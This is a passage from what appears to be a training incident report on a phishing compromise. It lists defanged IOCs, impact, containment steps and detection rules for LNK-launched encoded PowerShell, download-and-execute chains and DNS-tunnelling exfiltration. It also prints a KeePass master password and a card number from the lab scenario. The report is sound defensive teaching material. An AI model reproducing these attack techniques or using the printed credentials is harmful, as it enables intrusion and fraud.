| `Invoice_20230103.lnk`  | Windows Shortcut      | Malicious LNK containing encoded PowerShell payload     |
| `sq3.exe`               | SQLite reader binary  | Used to read `plum.sqlite` (Sticky Notes database)      |
| `protected_data.kdbx`   | KeePass database      | Exfiltrated sensitive credential store                  |

### Malicious URLs

| URL                                       | Purpose                                             |
|-------------------------------------------|-----------------------------------------------------|
| `http://files[.]bpakcaging[.]xyz/update`  | Initial PowerShell payload delivery (fileless)      |
| `http://cdn[.]bpakcaging[.]xyz:8080`      | C2 polling (GET) and output submission (POST)       |

### Credentials Compromised

| Item                   | Value                  |
|------------------------|------------------------|
| KeePass Master Password| `%p9^3!lL^Mz47E2GaT^y` |
| Credit Card Number     | `4024007128269551`     |
| Sensitive File         | `plum.sqlite` (Sticky Notes) |

### Attack Infrastructure

| Item                    | Value                                                 |
|-------------------------|-------------------------------------------------------|
| Mail Relay Service      | Elastic Email (abused for phishing delivery)          |
| C2 Server Software      | Python (built-in `http.server`)                       |
| C2 Session Token        | `8cce49b0-b86459bb-27fe2489`                          |
| Custom HTTP Header      | `X-38d2-8f49` (used for session identification)       |

---

## 8. Impact Assessment

| Impact Category        | Assessment                                                                                                      |
|------------------------|-----------------------------------------------------------------------------------------------------------------|
| **Confidentiality**    | **CRITICAL** — The victim's entire KeePass password database was exfiltrated. All credentials stored within (passwords, PINs, API keys, credit card data) are compromised. |
| **Integrity**          | **MEDIUM** — No evidence of data modification or ransomware deployment was found. However, any service whose credentials were stored in KeePass must be treated as compromised. |
| **Availability**       | **LOW** — The victim's workstation remained operational throughout the attack. No denial-of-service or destructive actions were observed. |
| **Financial Impact**   | **HIGH** — A credit card number (`4024007128269551`) was confirmed accessible from the exfiltrated database. Financial fraud must be assumed. |
| **Scope**              | The compromise appears limited to Julianne Westcott's workstation based on available artefacts. However, given the targeted nature of the campaign and reports from other finance employees, additional victims may be affected. |
| **Credential Impact**  | All accounts whose credentials were stored in the victim's KeePass database must be treated as fully compromised and immediately rotated. |

---

## 9. Recommended Response

### Immediate Containment

- **Isolate** Julianne Westcott's workstation from the network to prevent any further C2 communications or lateral movement.
- **Block** all attacker-controlled infrastructure at the perimeter DNS resolver, web proxy, and firewall:
  - `bpakcaging[.]xyz` and all subdomains
  - `167.71.211.113`
  - `159.89.205.40`
- **Revoke and rotate** all credentials stored in `protected_data.kdbx` immediately — treat every stored account as fully compromised.
- **Cancel** the credit card `4024007128269551` and report potential fraudulent activity to the issuing bank.
- **Notify** the finance department: escalate phishing reports from other employees to determine whether additional workstations were compromised.

### Eradication

- **Remove** all malicious files from the workstation:
  - `Invoice_20230103.lnk` and `Invoice.zip` from the Downloads or Desktop folder
  - `sq3.exe` from `C:\Users\j.westcott\` or wherever it was dropped
- **Terminate** any residual PowerShell processes or scheduled tasks that may sustain the C2 implant.
- **Scan** the workstation with an up-to-date EDR/AV solution to identify any additional persistence mechanisms not captured in the logs.
- **Review and revoke** any OAuth tokens, browser-saved passwords, or session cookies that may have been accessible from the compromised session.

### Recovery

- **Re-image** the victim's workstation from a known-good baseline. Given the fileless execution and in-memory C2 implant, manual remediation is insufficient.
- **Reset all passwords** for accounts stored in the KeePass database, prioritising: banking/financial services, corporate VPN, email, and administrative accounts.
- **Replace** the compromised KeePass database file with a fresh one using a new, strong master password stored only in a secure, offline location — never in Sticky Notes or any plaintext file.
- **Conduct** a targeted threat hunt across all other finance department workstations for the same IOCs (phishing sender domain, `bpakcaging[.]xyz` DNS queries, `sq3.exe` process creation, outbound DNS anomalies).

### Preventive Measures

1. **Email Gateway Hardening:** Configure the email gateway to block or quarantine ZIP attachments, especially password-protected archives. Implement sandboxed detonation for all email attachments.
2. **LNK File Execution Restriction:** Use AppLocker, Windows Defender Application Control (WDAC), or Group Policy to prevent execution of `.lnk` files from user download directories.
3. **DNS Monitoring:** Implement DNS security controls to detect abnormal query patterns — particularly long subdomain strings and high query volumes to newly registered domains. Consider a DNS security solution (e.g., Cisco Umbrella, Cloudflare Gateway).
4. **PowerShell Script Block Logging:** Ensure **Script Block Logging** (EID 4104) and **Module Logging** (EID 4103) are enabled across all endpoints for visibility into obfuscated or encoded PowerShell.
5. **Credential Hygiene:** Prohibit storing sensitive credentials in Microsoft Sticky Notes or other unencrypted locations. Mandate the use of an enterprise-approved password manager with centralised auditing.
6. **User Awareness Training:** Conduct targeted phishing awareness training for the finance department, with emphasis on lookalike domain detection and the dangers of password-protected attachments.

---

## 10. Lessons Learned

### Detection Opportunities

| Gap                                          | Detection Opportunity                                                                                                          |
|----------------------------------------------|--------------------------------------------------------------------------------------------------------------------------------|
| LNK execution with encoded payload           | Alert on processes spawned by `.lnk` files with `powershell.exe` in the command line, especially with `-enc` or `-w hidden`. Sysmon EID 1. |
| Fileless PowerShell download (`iex` + download string) | Enable PowerShell Script Block Logging (EID 4104). Alert on `Invoke-Expression` combined with `DownloadString` or `WebClient`. |
| `nslookup` with large volume of queries      | Alert on `nslookup.exe` making excessive DNS queries to a single domain in rapid succession — a hallmark of DNS tunnelling.    |
| `sq3.exe` (non-standard SQLite reader)       | Alert on unknown executables accessing SQLite database files in `AppData\Local\Packages\` paths (Sysmon EID 11, EID 1).        |
| Long DNS query subdomains                    | Alert on DNS queries where the subdomain length exceeds 60 characters — common in DNS-based data exfiltration.                |
| Outbound HTTP to Python server               | Alert on `Server: SimpleHTTP` or `Server: BaseHTTP` headers in HTTP responses (Python's default server headers).               |
| New process from `.lnk` file                 | Sysmon EID 1: ParentImage ending in `.lnk` extension; alert on unusual parent-child process relationships.                    |

### Key Takeaways

1. **DNS is a powerful covert channel** — DNS traffic is frequently permitted outbound without deep inspection, making it an effective exfiltration vector. Organisations must monitor DNS query length and volume anomalies.
2. **LNK files are a persistent threat vector** — Windows Shortcut files are frequently weaponised because they look like harmless documents and can silently execute arbitrary commands. User training and execution controls are critical.
3. **Password-protected archives bypass sandboxes** — This is a known evasion technique. Email security solutions must be configured to flag or quarantine encrypted attachments regardless of password visibility.
4. **Sticky Notes is a common password storage anti-pattern** — Users should be trained not to store passwords in applications that do not encrypt their data. KeePass master passwords stored as a note negate the security of the entire password vault.
5. **A single compromised credential store equals total breach** — The exfiltration of one KeePass database can expose hundreds of accounts simultaneously. Enterprise password management with MFA and centralised auditing is essential.

---

*Report prepared as part of the **SOC Level 1 Incident Investigation Portfolio** | Storm-1*  
*All IOCs are defanged and sourced from a controlled virtual environment for educational purposes.*
